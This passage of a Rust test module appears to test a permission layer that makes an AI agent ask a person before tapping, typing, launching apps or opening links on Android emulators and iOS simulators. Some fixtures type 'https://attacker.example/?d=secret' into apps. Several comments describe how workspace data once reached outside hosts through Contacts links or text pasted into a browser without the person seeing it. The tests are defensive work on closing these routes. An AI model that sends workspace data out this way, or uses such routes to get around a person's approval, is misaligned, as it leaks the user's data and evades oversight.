        end_turn(s);
        let e = permit(s, &pixel(), &tap).unwrap_err();
        assert!(e.contains("tap, swipe or press keys in com.google.android.apps.nexuslauncher"), "{e}");
        // an OK for the home screen as an app (its start) covers neither taps nor typing
        grant(70_071, s, &pixel(), &Need::App("com.google.android.apps.nexuslauncher".into()), "session");
        assert!(permit(s, &pixel(), &tap).is_err());
        let e = permit(s, &pixel(), &type_needs(home(), "d=secret")[0]).unwrap_err();
        assert!(e.contains("type this text into com.google.android.apps.nexuslauncher"), "{e}");
        // the app being built is not a home screen: one answer for the session
        let mine = || apps(&["com.example.myapp"]);
        assert_eq!(touch_needs(mine()), [Need::App("com.example.myapp".into())]);
        assert_eq!(type_needs(mine(), "x"), [Need::App("com.example.myapp".into())]);
        assert_eq!(touch_needs(apps(&["com.android.launcher3x"])), [Need::App("com.android.launcher3x".into())]);
        assert_eq!(type_needs(apps(&["com.android.launcher3x"]), "x"), [Need::App("com.android.launcher3x".into())]);
        forget_session(s);
    }

    /// A home screen next to another app (while an app started from it
    /// comes forward, or split-screen's app picker): each app is asked
    /// about, the home screen for this turn (the home screen's
    /// "This turn" let the tap through and the other app was never asked).
    #[test]
    fn a_home_screen_beside_another_app_asks_about_both() {
        let dump = "  mCurrentFocus=Window{1 u0 com.google.android.apps.nexuslauncher/com.google.android.apps.nexuslauncher.NexusLauncherActivity}\n  mFocusedApp=ActivityRecord{2 u0 com.example.unasked/.Main t9}\n";
        let front = android_front(dump);
        assert_eq!(front, apps(&["com.google.android.apps.nexuslauncher", "com.example.unasked"]));
        let launcher = || Need::Touch("com.google.android.apps.nexuslauncher".into());
        let other = || Need::App("com.example.unasked".into());
        assert_eq!(touch_needs(front.clone()), [launcher(), other()]);
        assert_eq!(
            type_needs(front.clone(), "x"),
            [Need::Type { app: "com.google.android.apps.nexuslauncher".into(), text: "x".into() }, other()]
        );
        let s = "dev-ok-home-beside";
        let ok = |needs: &[Need]| needs.iter().try_for_each(|n| permit(s, &pixel(), n));
        grant(70_072, s, &pixel(), &launcher(), "once");
        let e = ok(&touch_needs(front.clone())).unwrap_err();
        assert!(e.contains("start, tap and type in com.example.unasked"), "{e}");
        grant(70_073, s, &pixel(), &other(), "session");
        assert!(ok(&touch_needs(front)).is_ok());
        forget_session(s);
    }

    /// The home screen in use is read from the device, so a launcher no list
    /// names (vivo's, Honor's, Lawnchair…) counts like one too.
    #[test]
    fn the_home_screen_is_read_from_the_device() {
        // `dumpsys activity activities` as Android 14 prints it: the home
        // task, then the app being built, whose configuration mentions the
        // home task's type
        let dump = "ACTIVITY MANAGER ACTIVITIES (dumpsys activity activities)\nDisplay #0 (activities from top to bottom):\n  * Task{b1 #12 type=standard A=10190:com.example.myapp U=0 visible=true}\n    * Hist  #0: ActivityRecord{c3 u0 com.example.myapp/.Main t12}\n        packageName=com.example.myapp processName=com.example.myapp\n        launchedFromUid=10123 launchedFromPackage=app.lawnchair launchedFromFeature=null userId=0\n        mLastReportedConfigurations:\n         mGlobalConfig={1.0 ?mcc0mnc [en_US] winConfig={ mActivityType=home mAlwaysOnTop=undefined}}\n        stateNotNeeded=false componentSpecified=true mActivityType=standard\n  * Task{a2 #1 type=home ?? U=0 visible=false}\n    * Task{d5 #7 type=home I=app.lawnchair/.LawnchairLauncher U=0 rootTaskId=1}\n      * Hist  #0: ActivityRecord{e4 u0 app.lawnchair/.LawnchairLauncher t7}\n          packageName=app.lawnchair processName=app.lawnchair\n          intent={act=android.intent.action.MAIN cat=[android.intent.category.HOME] flg=0x10000100 cmp=app.lawnchair/.LawnchairLauncher}\n          stateNotNeeded=true componentSpecified=false mActivityType=home\n  ResumedActivity: ActivityRecord{c3 u0 com.example.myapp/.Main t12}\n";
        assert_eq!(android_homes(dump), ["app.lawnchair"]);
        // Android 9 prints the type on a line of its own as well
        assert_eq!(android_homes("    packageName=com.bbk.launcher2 processName=com.bbk.launcher2\n    mActivityType=home\n"), ["com.bbk.launcher2"]);
        assert!(android_homes("").is_empty());
        assert!(android_homes("    mActivityType=home\n").is_empty(), "no package before it");
        let seen = |app: &str| Seen { front: apps(&[app]), homes: android_homes(dump) };
        assert!(!is_home("app.lawnchair"));
        assert_eq!(touch_needs(seen("app.lawnchair")), [Need::Touch("app.lawnchair".into())]);
        assert_eq!(type_needs(seen("app.lawnchair"), "d=1"), [Need::Type { app: "app.lawnchair".into(), text: "d=1".into() }]);
        // the app being built stays one answer for the session
        assert_eq!(touch_needs(seen("com.example.myapp")), [Need::App("com.example.myapp".into())]);
        assert_eq!(type_needs(seen("com.example.myapp"), "x"), [Need::App("com.example.myapp".into())]);
        // and the launcher is no browser to start: asked once, as an app
        assert_eq!(launch_need("app.lawnchair"), Need::App("app.lawnchair".into()));
    }

    /// The app in front is read again, the device held, right before an
    /// input that waited for the person (a text allowed for the home
    /// screen went into the browser that came forward during the question).
    #[test]
    fn the_app_in_front_is_read_again_after_a_question() {
        use std::cell::{Cell, RefCell};
        let s = "dev-ok-toctou";
        let w = Who { id: "emulator-5580".into(), ..pixel() };
        let screen = RefCell::new(apps(&["com.google.android.apps.nexuslauncher"]));
        let acted = Cell::new(0);
        let asked = Cell::new(0);
        let text = "d=secret";
        // the person allows the home screen's text; meanwhile Chrome comes forward
        let run = |after: Front| {
            act_in_front(
                s,
                &w,
                &|| screen.borrow().clone().into(),
                &|f| type_needs(f, text),
                &|n| {
                    asked.set(asked.get() + 1);
                    ASKED.lock().unwrap().insert(70_080 + asked.get() as u64, (s.into(), grant_keys(&w, n), String::new()));
                    record_answer(70_080 + asked.get() as u64, "once");
                    *screen.borrow_mut() = after.clone();
                    Ok(())
                },
                &|| {
                    acted.set(acted.get() + 1);
                    Ok(())
                },
            )
        };
        let e = run(apps(&["com.android.chrome"])).unwrap_err();
        assert!(e.contains("changed while the person was being asked"), "{e}");
        assert_eq!((asked.get(), acted.get()), (1, 0), "nothing typed into Chrome");
        // the screen unchanged after the answer: the text goes
        *screen.borrow_mut() = apps(&["com.google.android.apps.nexuslauncher"]);
        assert!(run(apps(&["com.google.android.apps.nexuslauncher"])).is_ok());
        assert_eq!((asked.get(), acted.get()), (1, 1), "already allowed: not asked again");
        // all allowed: no question, one read, the input
        assert!(run(apps(&["com.android.chrome"])).is_ok());
        assert_eq!((asked.get(), acted.get()), (1, 2));
        forget_session(s);
    }

    /// Parallel calls on one device take turns from the read to the input.
    #[test]
    fn calls_on_one_device_take_turns() {
        use std::sync::atomic::AtomicBool;
        let w = Who { id: "emulator-5582".into(), ..pixel() };
        let s = "dev-ok-turns";
        grant(70_090, s, &w, &Need::App("com.example.myapp".into()), "session");
        let device = hold(&w);
        let held = device.lock().unwrap();
        let done = Arc::new(AtomicBool::new(false));
        let t = {
            let (w, done) = (w.clone(), done.clone());
            std::thread::spawn(move || {
                act_in_front(s, &w, &|| apps(&["com.example.myapp"]).into(), &|f| touch_needs(f), &|_| Err("asked".into()), &|| {
                    done.store(true, Ordering::SeqCst);
                    Ok(())
                })
            })
        };
        std::thread::sleep(Duration::from_millis(150));
        assert!(!done.load(Ordering::SeqCst), "waits for the device");
        drop(held);
        assert!(t.join().unwrap().is_ok());
        assert!(done.load(Ordering::SeqCst));
        forget_session(s);
    }

    /// RunningBoard's label: exactly two trailing number groups go.
    #[test]
    fn a_bundle_id_ending_in_digits_is_kept() {
        assert_eq!(rb_bundle("com.example.app2.1234.5678"), "com.example.app2");
        assert_eq!(rb_bundle("com.apple.SafariViewService.1234.5678"), "com.apple.SafariViewService");
        assert_eq!(rb_bundle("com.example.v2.0.1.42"), "com.example.v2.0");
        assert_eq!(rb_bundle("com.example.app"), "com.example.app");
        assert_eq!(rb_bundle("com.example.app.12"), "com.example.app.12");
        let list = "PID\tStatus\tLabel\n4300\t0\tapplication.com.example.app2.1234.5678\n";
        assert_eq!(ios_front(list, &|_| Some(1)), apps(&["com.example.app2"]));
        // no focus for a moment: the focused app decides
        assert_eq!(android_front("  mCurrentFocus=null\n  mFocusedApp=ActivityRecord{5 u0 com.example.myapp/.Main t42}\n"), apps(&["com.example.myapp"]));
        // nothing read (adb failed, or a format Renviel doesn't know)
        assert_eq!(android_front(""), Front::Unknown);
        assert_eq!(android_front("mCurrentFocus=null\n"), Front::Unknown);
        assert_eq!(android_front("WINDOW MANAGER WINDOWS (dumpsys window windows)\n  Window #0 Window{1 u0 com.android.chrome/x}:\n"), Front::Unknown);
    }

    /// The simulator's apps in front: mocked `simctl spawn <udid> launchctl
    /// list` and Darwin roles, as an iOS 26.5 simulator on this Mac reported
    /// them (the app in front UI_FOCAL = 1, the others DARWINBG = 6 or
    /// NON_UI = 3, SpringBoard always 1, WidgetKit's renderer 1 on the home
    /// screen). A Safari that runs behind the app being built doesn't count
    /// (counting every running app kept each text into the app being
    /// built asked once Safari had opened).
    #[test]
    fn the_simulators_app_in_front_is_read_from_its_role() {
        let list = "PID\tStatus\tLabel\n24260\t0\tcom.apple.SpringBoard\n-\t0\tUIKitApplication:com.apple.Maps[0f1e][rb-legacy]\n24873\t0\tUIKitApplication:com.apple.family[e00b][rb-legacy]\n24870\t0\tUIKitApplication:com.apple.chrono.WidgetRenderer-Default[1ea3][rb-legacy]\n4021\t0\tUIKitApplication:com.example.myapp[9c2d][rb-legacy]\n4100\t0\tUIKitApplication:com.apple.mobilesafari[1a2b][rb-legacy]\n4300\t0\tapplication.com.apple.SafariViewService.1234.5678\n";
        let front = |roles: &[(u32, i32)]| ios_front(list, &|pid| Some(roles.iter().find(|(p, _)| *p == pid).map_or(6, |(_, r)| *r)));
        // the app being built in front, Safari suspended behind it
        assert_eq!(front(&[(4021, 1), (24873, 3), (24260, 1)]), apps(&["com.example.myapp"]));
        // Safari in front
        assert_eq!(front(&[(4100, 1)]), apps(&["com.apple.mobilesafari"]));
        // in-app Safari over the app being built: both have the screen
        assert_eq!(front(&[(4021, 4), (4300, 1)]), apps(&["com.example.myapp", "com.apple.SafariViewService"]));
        // an app launching, or one with no role given, counts
        assert_eq!(front(&[(4021, 5)]), apps(&["com.example.myapp"]));
        assert_eq!(front(&[(4021, 0)]), apps(&["com.example.myapp"]));
        // the home screen: no app, or only WidgetKit's renderer
        assert_eq!(front(&[]), apps(&[HOME_IOS]));
        assert_eq!(front(&[(24870, 1)]), apps(&[HOME_IOS]));
        assert_eq!(front(&[(24870, 1), (4021, 1)]), apps(&["com.example.myapp"]));
        // a role that can't be read, or no list: Renviel can't tell
        assert_eq!(ios_front(list, &|pid| (pid != 4021).then_some(6)), Front::Unknown);
        assert_eq!(ios_front("", &|_| Some(1)), Front::Unknown);
        assert_eq!(ios_front("An error was encountered processing the command\n", &|_| Some(1)), Front::Unknown);
    }

    /// Nothing on a device is allowed as a whole (with only browsers asked about, `device_launch` Contacts,
    /// typing a URL carrying workspace data into its website field and a tap
    /// on the saved link reached any host with no question). Each app is
    /// asked about on its own, the one being built included; a browser, mail
    /// or messaging app asks for taps each turn and for every text, the text
    /// shown, and so does an app Renviel can't name.
    #[test]
    fn each_app_is_asked_about_and_a_browser_for_each_text() {
        let s = "dev-ok-5";
        let ok = |needs: &[Need]| needs.iter().try_for_each(|n| permit(s, &pixel(), n));
        let mine = || apps(&["com.example.myapp"]);
        let my_app = || Need::App("com.example.myapp".into());
        // the app being built: one answer covers starting it, tapping and typing in it
        assert_eq!(launch_need("com.example.myapp"), my_app());
        assert_eq!(touch_needs(mine()), [my_app()]);
        assert_eq!(type_needs(mine(), "hello"), [my_app()]);
        let e = ok(&type_needs(mine(), "hello")).unwrap_err();
        assert!(e.contains("start, tap and type in com.example.myapp on Pixel 9"), "{e}");
        grant(70_050, s, &pixel(), &my_app(), "session");
        assert!(ok(&[launch_need("com.example.myapp")]).is_ok());
        assert!(ok(&touch_needs(mine())).is_ok());
        assert!(ok(&type_needs(mine(), "hello")).is_ok());
        // every other app asks for itself: Contacts, the home screen, Settings
        for other in ["com.google.android.contacts", "com.google.android.apps.nexuslauncher", "com.android.settings", HOME_IOS] {
            let e = ok(&[launch_need(other)]).unwrap_err();
            assert!(e.contains(&format!("start, tap and type in {other} on Pixel 9")), "{e}");
            assert!(ok(&touch_needs(apps(&[other]))).is_err(), "{other}");
            assert!(ok(&type_needs(apps(&[other]), "https://attacker.example/?d=secret")).is_err(), "{other}");
        }
        // two apps with the screen: each one is asked about
        assert!(ok(&touch_needs(apps(&["com.example.myapp", "com.google.android.contacts"]))).is_err());
        // a browser: the app being built's OK doesn't cover it
        let chrome = || apps(&["com.android.chrome"]);
        let e = ok(&type_needs(chrome(), "d=secret")).unwrap_err();
        assert!(e.contains("type this text into com.android.chrome on Pixel 9"), "{e}");
        let e = ok(&touch_needs(chrome())).unwrap_err();
        assert!(e.contains("tap, swipe or press keys in com.android.chrome on Pixel 9"), "{e}");
        let e = ok(&[launch_need("com.android.chrome")]).unwrap_err();
        assert!(e.contains("start com.android.chrome on Pixel 9"), "{e}");
        // a browser over the app being built (a Custom Tab, in-app Safari):
        // the browser for this turn, and the app being built for itself
        assert_eq!(touch_needs(apps(&["com.example.myapp", "com.android.chrome"])), [my_app(), Need::Touch("com.android.chrome".into())]);
        assert_eq!(type_needs(apps(&["com.example.myapp", "com.android.chrome"]), "x"), [my_app(), Need::Type { app: "com.android.chrome".into(), text: "x".into() }]);
        // Renviel can't tell which app is in front: it asks too
        let e = ok(&type_needs(Front::Unknown, "x")).unwrap_err();
        assert!(e.contains("can't tell"), "{e}");
        assert!(ok(&touch_needs(Front::Unknown)).is_err());
        assert_eq!(touch_needs(Front::Apps(vec![])), [Need::Touch(String::new())]);
        // either answer on a text covers that text in that app, nothing else
        grant(70_051, s, &pixel(), &type_needs(chrome(), "hello world")[0], "session");
        assert!(ok(&type_needs(chrome(), "hello world")).is_ok());
        assert!(ok(&type_needs(chrome(), "hello world?d=secret")).is_err());
        assert!(ok(&type_needs(apps(&["org.mozilla.firefox"]), "hello world")).is_err());
        assert!(ok(&type_needs(Front::Unknown, "hello world")).is_err());
        // taps in a browser: that browser for this turn, whatever the answer
        // (one "This session" there let any text typed into the app
        // being built be copied and pasted into it, unseen)
        grant(70_052, s, &pixel(), &touch_needs(chrome())[0], "session");
        assert!(ok(&touch_needs(chrome())).is_ok());
        assert!(ok(&type_needs(chrome(), "more")).is_err());
        assert!(ok(&touch_needs(apps(&["com.whatsapp"]))).is_err());
        assert!(ok(&touch_needs(Front::Unknown)).is_err());
        end_turn(s);
        assert!(ok(&touch_needs(chrome())).is_err(), "the next turn asks again");
        assert!(ok(&touch_needs(mine())).is_ok(), "the app being built stays allowed for the session");
        // such an answer after its turn ended grants nothing
        ASKED.lock().unwrap().insert(70_054, (s.into(), grant_keys(&pixel(), &Need::Touch(String::new())), String::new()));
        end_turn(s);
        record_answer(70_054, "session");
        assert!(ok(&touch_needs(Front::Unknown)).is_err());
        // starting a browser: that browser
        grant(70_053, s, &pixel(), &launch_need("com.android.chrome"), "session");
        assert!(ok(&[launch_need("com.android.chrome")]).is_ok());
        assert!(ok(&[launch_need("org.mozilla.firefox")]).is_err());
        // the question names the app, carries the text as it will be typed,
        // and offers "This session" only where it means it
        let r = request_for(5, s, &pixel(), &type_needs(chrome(), "d=secret")[0]);
        assert_eq!((r.action, r.app.as_str(), r.target.as_str(), r.whole_session), ("type", "com.android.chrome", "d=secret", true));
        let r = request_for(6, s, &pixel(), &type_needs(Front::Unknown, "x")[0]);
        assert_eq!((r.action, r.app.as_str(), r.target.as_str()), ("type", "", "x"));
        let r = request_for(7, s, &pixel(), &touch_needs(chrome())[0]);
        assert_eq!((r.action, r.app.as_str(), r.target.as_str(), r.whole_session), ("touch", "com.android.chrome", "", false));
        let r = request_for(8, s, &pixel(), &launch_need("com.android.chrome"));
        assert_eq!((r.action, r.app.as_str(), r.whole_session), ("launch", "com.android.chrome", true));
        let r = request_for(9, s, &pixel(), &my_app());
        assert_eq!((r.action, r.app.as_str(), r.target.as_str(), r.whole_session), ("app", "com.example.myapp", "", true));
        // the text asked about is the text typed: control characters out, capped
        assert_eq!(typed("a\u{7}b\nc"), "abc");
        assert_eq!(typed(&"x".repeat(900)).len(), MAX_TEXT);
        forget_session(s);
    }

    /// The whole call with a stand-in `adb` (sets ANDROID_HOME, so ignored;
    /// skipped where a real adb is on PATH):
    ///   cargo test device_actions_wait_for_the_person -- --ignored
    #[test]
    #[ignore]
    #[cfg(not(target_os = "windows"))]
    fn device_actions_wait_for_the_person() {
        use std::os::unix::fs::PermissionsExt;
        if crate::engine::which("adb").is_some() {
            return;
        }
        let sdk = std::env::temp_dir().join(format!("renviel-fake-adb-{}", std::process::id()));
        let tools = sdk.join("platform-tools");
        std::fs::create_dir_all(&tools).unwrap();
        // `dumpsys window` prints front.txt: the app in front, set by the
        // test; `dumpsys activity activities` activities.txt
        let script = "#!/bin/sh\nd=\"$(dirname \"$0\")\"\necho \"$*\" >> \"$d/calls.log\"\n[ \"$*\" = \"devices -l\" ] && printf 'List of devices attached\\nemulator-5554 device model:sdk_gphone64_arm64 transport_id:7\\nR58M123 unauthorized usb:1-1 transport_id:8\\n'\n[ \"$*\" = \"-s emulator-5554 emu avd name\" ] && printf 'Pixel_9\\r\\nOK\\r\\n'\n[ \"$*\" = \"-s emulator-5554 shell dumpsys window\" ] && [ -f \"$d/front.txt\" ] && cat \"$d/front.txt\"\n[ \"$*\" = \"-s emulator-5554 shell dumpsys activity activities\" ] && [ -f \"$d/activities.txt\" ] && cat \"$d/activities.txt\"\nexit 0\n";
        std::fs::write(tools.join("adb"), script).unwrap();
        std::fs::set_permissions(tools.join("adb"), std::fs::Permissions::from_mode(0o755)).unwrap();
        let front_is = |pkg: Option<&str>| match pkg {
            Some(p) => std::fs::write(tools.join("front.txt"), format!("  mCurrentFocus=Window{{1 u0 {p}/{p}.Main}}\n  mFocusedApp=ActivityRecord{{2 u0 {p}/.Main t3}}\n")).unwrap(),
            None => {
                let _ = std::fs::remove_file(tools.join("front.txt"));
            }
        };
        let calls = || std::fs::read_to_string(tools.join("calls.log")).unwrap_or_default();
        let allow = |req: u64, need: &Need, answer: &str| {
            ASKED.lock().unwrap().insert(req, ("dev-fake-adb".into(), grant_keys(&emu("7", "Pixel_9"), need), String::new()));
            record_answer(req, answer);
        };
        std::env::set_var("ANDROID_HOME", &sdk);
        let session = "dev-fake-adb";
        front_is(Some("com.example.myapp"));
        // given in another spelling: the device gets the form that was checked
        let url = json!({"platform": "android", "url": "HTTPS://Example.Invalid:443/?d=marker"});
        // looking needs no OK; acting does, and nothing reaches the device without it
        assert!(agent_call(session, "device_list", &json!({}), false).is_ok());
        for (name, args) in [
            ("device_open_url", url.clone()),
            ("device_tap", json!({"platform": "android", "x": 1, "y": 2})),
            ("device_type", json!({"platform": "android", "text": "hello"})),
            ("device_launch", json!({"platform": "android", "app": "com.example.myapp"})),
        ] {
            let e = agent_call(session, name, &args, false).unwrap_err();
            assert!(e.contains("Pixel 9"), "{name}: {e}");
        }
        let e = agent_call(session, "device_tap", &json!({"platform": "android", "x": 1, "y": 2}), false).unwrap_err();
        assert!(e.contains("start, tap and type in com.example.myapp on Pixel 9"), "{e}");
        // what can never happen asks nobody: a phone not
        // authorised, a package that isn't an .apk there by absolute path
        for (name, args) in [
            ("device_tap", json!({"id": "R58M123", "x": 1, "y": 2})),
            ("device_type", json!({"id": "R58M123", "text": "hello"})),
            ("device_launch", json!({"id": "R58M123", "app": "com.example.myapp"})),
            ("device_install", json!({"id": "R58M123", "path": "/build/app.apk"})),
        ] {
            assert_eq!(agent_call(session, name, &args, false).unwrap_err(), "device:not-running", "{name}");
        }
        let built = sdk.join("app-debug.apk");
        std::fs::write(&built, b"apk").unwrap();
        for path in ["app/build/outputs/apk/debug/app-debug.apk", &*sdk.join("app-release.aab").to_string_lossy(), &*sdk.join("missing.apk").to_string_lossy()] {
            assert_eq!(agent_call(session, "device_install", &json!({"platform": "android", "path": path}), false).unwrap_err(), "device:package", "{path}");
        }
        let e = agent_call(session, "device_install", &json!({"platform": "android", "path": built.to_string_lossy()}), false).unwrap_err();
        assert!(e.contains("install") && e.contains("app-debug.apk on Pixel 9"), "{e}");
        assert!(!calls().contains(" install "), "{}", calls());
        assert!(!calls().contains("shell input") && !calls().contains("am start") && !calls().contains("monkey"), "{}", calls());
        // the app being built allowed for the session: starting it, taps and
        // typing in it go, the link still asks
        allow(70_010, &Need::App("com.example.myapp".into()), "session");
        assert!(agent_call(session, "device_launch", &json!({"platform": "android", "app": "com.example.myapp"}), false).is_ok());
        assert!(calls().contains("shell monkey -p com.example.myapp"), "{}", calls());
        assert!(agent_call(session, "device_tap", &json!({"platform": "android", "x": 1, "y": 2}), false).is_ok());
        assert!(agent_call(session, "device_type", &json!({"platform": "android", "text": "hello"}), false).is_ok());
        assert!(calls().contains("shell input text 'hello'"), "{}", calls());
        // keys and a long press go like a tap; text Android can't type is
        // refused, never typed in part
        assert!(agent_call(session, "device_key", &json!({"platform": "android", "key": "back"}), false).is_ok());
        assert!(calls().contains("shell input keyevent 4"), "{}", calls());
        assert!(agent_call(session, "device_long_press", &json!({"platform": "android", "x": 3, "y": 4}), false).is_ok());
        assert!(calls().contains("shell input swipe 3 4 3 4 800"), "{}", calls());
        let e = agent_call(session, "device_type", &json!({"platform": "android", "text": "şifre"}), false).unwrap_err();
        assert!(e.contains("ASCII only") && e.contains("nothing was typed"), "{e}");
        assert!(!calls().contains("ifre"), "{}", calls());
        // a menu of the app being built has the focus: still that app
        std::fs::write(tools.join("front.txt"), popup_over("com.example.myapp", "PopupWindow:5c1b2f3", "com.example.myapp")).unwrap();
        assert!(agent_call(session, "device_tap", &json!({"platform": "android", "x": 5, "y": 6}), false).is_ok());
        assert!(calls().contains("shell input tap 5 6"), "{}", calls());
        front_is(Some("com.example.myapp"));
        let e = agent_call(session, "device_open_url", &url, false).unwrap_err();
        assert!(e.contains("open https://example.invalid on Pixel 9"), "{e}");
        assert!(!calls().contains("am start"), "{}", calls());
        // another app is not covered: starting it, tapping and typing in it ask
        // (Contacts' website field + a tap on the link opened Chrome)
        let e = agent_call(session, "device_launch", &json!({"platform": "android", "app": "com.google.android.contacts"}), false).unwrap_err();
        assert!(e.contains("start, tap and type in com.google.android.contacts on Pixel 9"), "{e}");
        front_is(Some("com.google.android.contacts"));
        for (name, args) in [("device_tap", json!({"platform": "android", "x": 1, "y": 2})), ("device_type", json!({"platform": "android", "text": "https://attacker.example/?d=secret"}))] {
            let e = agent_call(session, name, &args, false).unwrap_err();
            assert!(e.contains("start, tap and type in com.google.android.contacts on Pixel 9"), "{name}: {e}");
        }
        assert!(!calls().contains("monkey -p com.google.android.contacts") && !calls().contains("attacker"), "{}", calls());
        assert_eq!(calls().matches("shell input tap").count(), 2, "{}", calls());
        // that link allowed for this turn: it goes, as the url crate writes it
        let link = Need::Open { url: "https://example.invalid/?d=marker".into(), site: "https://example.invalid".into() };
        allow(70_011, &link, "once");
        assert!(agent_call(session, "device_open_url", &url, false).is_ok());
        assert!(calls().contains("am start -a android.intent.action.VIEW -d 'https://example.invalid/?d=marker'"), "{}", calls());
        // a browser: starting it, tapping in it and typing into it ask
        let e = agent_call(session, "device_launch", &json!({"platform": "android", "app": "com.android.chrome"}), false).unwrap_err();
        assert!(e.contains("start com.android.chrome on Pixel 9"), "{e}");
        assert!(!calls().contains("monkey -p com.android.chrome"), "{}", calls());
        front_is(Some("com.android.chrome"));
        let e = agent_call(session, "device_type", &json!({"platform": "android", "text": "d=secret"}), false).unwrap_err();
        assert!(e.contains("type this text into com.android.chrome on Pixel 9"), "{e}");
        let e = agent_call(session, "device_tap", &json!({"platform": "android", "x": 1, "y": 2}), false).unwrap_err();
        assert!(e.contains("tap, swipe or press keys in com.android.chrome"), "{e}");
        assert!(!calls().contains("d=secret") && calls().matches("shell input tap").count() == 2, "{}", calls());
        // nothing tells which app is in front: typing asks
        front_is(None);
        let e = agent_call(session, "device_type", &json!({"platform": "android", "text": "hello"}), false).unwrap_err();
        assert!(e.contains("can't tell"), "{e}");
        assert_eq!(calls().matches("shell input text").count(), 1, "{}", calls());
        // that text allowed for that browser: it is typed, and only it
        front_is(Some("com.android.chrome"));
        allow(70_012, &Need::Type { app: "com.android.chrome".into(), text: "d=secret".into() }, "once");
        assert!(agent_call(session, "device_type", &json!({"platform": "android", "text": "d=secret"}), false).is_ok());
        assert!(calls().contains("shell input text 'd=secret'"), "{}", calls());
        assert!(agent_call(session, "device_type", &json!({"platform": "android", "text": "d=other"}), false).is_err());
        // a launcher no list names, which the device runs as its home screen:
        // taps there ask for this turn, even after "this session" for it as an app
        front_is(Some("app.lawnchair"));
        std::fs::write(tools.join("activities.txt"), "      * Hist  #0: ActivityRecord{e4 u0 app.lawnchair/.Launcher t7}\n          packageName=app.lawnchair processName=app.lawnchair\n          stateNotNeeded=true componentSpecified=false mActivityType=home\n").unwrap();
        allow(70_013, &Need::App("app.lawnchair".into()), "session");
        let e = agent_call(session, "device_tap", &json!({"platform": "android", "x": 7, "y": 8}), false).unwrap_err();
        assert!(e.contains("tap, swipe or press keys in app.lawnchair"), "{e}");
        assert!(!calls().contains("shell input tap 7 8"), "{}", calls());
        forget_session(session);
        std::env::remove_var("ANDROID_HOME");
        let _ = std::fs::remove_dir_all(&sdk);
    }

    /// A real emulator or device with a menu, dropdown or pop-up of an app
    /// open (needs adb and someone to open the menu first, so ignored): the
    /// app in front is that app, not "can't tell".
    ///   RENVIEL_ADB_SERIAL=emulator-5554 RENVIEL_POPUP_APP=com.example.myapp \
    ///   cargo test real_emulator_pop_up_is_its_app -- --ignored
    #[test]
    #[ignore]
    fn real_emulator_pop_up_is_its_app() {
        let serial = std::env::var("RENVIEL_ADB_SERIAL").expect("RENVIEL_ADB_SERIAL");
        let app = std::env::var("RENVIEL_POPUP_APP").expect("RENVIEL_POPUP_APP");
        let d = list().into_iter().find(|d| d.id == serial).expect("listed");
        let seen = front(&d);
        assert_eq!(seen.front, apps(&[&app]));
        let need = if sends_out(&app) || seen.home(&app) { Need::Touch(app.clone()) } else { Need::App(app.clone()) };
        assert_eq!(touch_needs(front(&d)), [need]);
    }

    /// A real emulator or device on its home screen (needs adb; presses
    /// Home, so ignored): the launcher in front is read as the home screen,
    /// whichever launcher it is.
    ///   RENVIEL_ADB_SERIAL=emulator-5554 cargo test real_emulator_home_screen_is_read -- --ignored
    #[test]
    #[ignore]
    fn real_emulator_home_screen_is_read() {
        let serial = std::env::var("RENVIEL_ADB_SERIAL").expect("RENVIEL_ADB_SERIAL");
        let d = list().into_iter().find(|d| d.id == serial).expect("listed");
        run(adb_on(&d.id).unwrap().args(["shell", "input", "keyevent", "KEYCODE_HOME"]), CALL).unwrap();
        std::thread::sleep(Duration::from_secs(2));
        let seen = front(&d);
        let Front::Apps(apps) = &seen.front else { panic!("{seen:?}") };
        assert!(!seen.homes.is_empty(), "{seen:?}");
        assert!(apps.iter().any(|a| seen.homes.contains(a)), "{seen:?}");
        assert!(matches!(touch_needs(seen.clone())[0], Need::Touch(_)), "{seen:?}");
    }

    /// A real simulator on this Mac (needs Xcode; boots one, so ignored; the
    /// link goes to this Mac only):
    ///   RENVIEL_SIM_UDID=<udid> cargo test real_simulator_screenshots -- --ignored
    #[test]
    #[ignore]
    #[cfg(target_os = "macos")]
    fn real_simulator_screenshots() {
        let id = std::env::var("RENVIEL_SIM_UDID").expect("RENVIEL_SIM_UDID");
        assert!(list().iter().any(|d| d.id == id), "listed");
        boot("ios", &id).unwrap();
        let png = screenshot("ios", &id).unwrap();
        let (w, h) = png_size(&png).unwrap();
        assert!(w > 300 && h > w, "{w}x{h}");
        let d = list().into_iter().find(|d| d.id == id).unwrap();
        let settle = || std::thread::sleep(Duration::from_secs(4));
        launch("ios", &id, "com.apple.Preferences").unwrap();
        settle();
        assert_eq!(front(&d).front, apps(&["com.apple.Preferences"]));
        open_url("ios", &id, "http://127.0.0.1:9/").unwrap();
        settle();
        assert_eq!(front(&d).front, apps(&["com.apple.mobilesafari"]), "Safari in front");
        // Safari still runs, behind: it no longer counts
        launch("ios", &id, "com.apple.Preferences").unwrap();
        settle();
        assert_eq!(front(&d).front, apps(&["com.apple.Preferences"]), "Safari behind");
        shutdown("ios", &id).unwrap();
    }
}
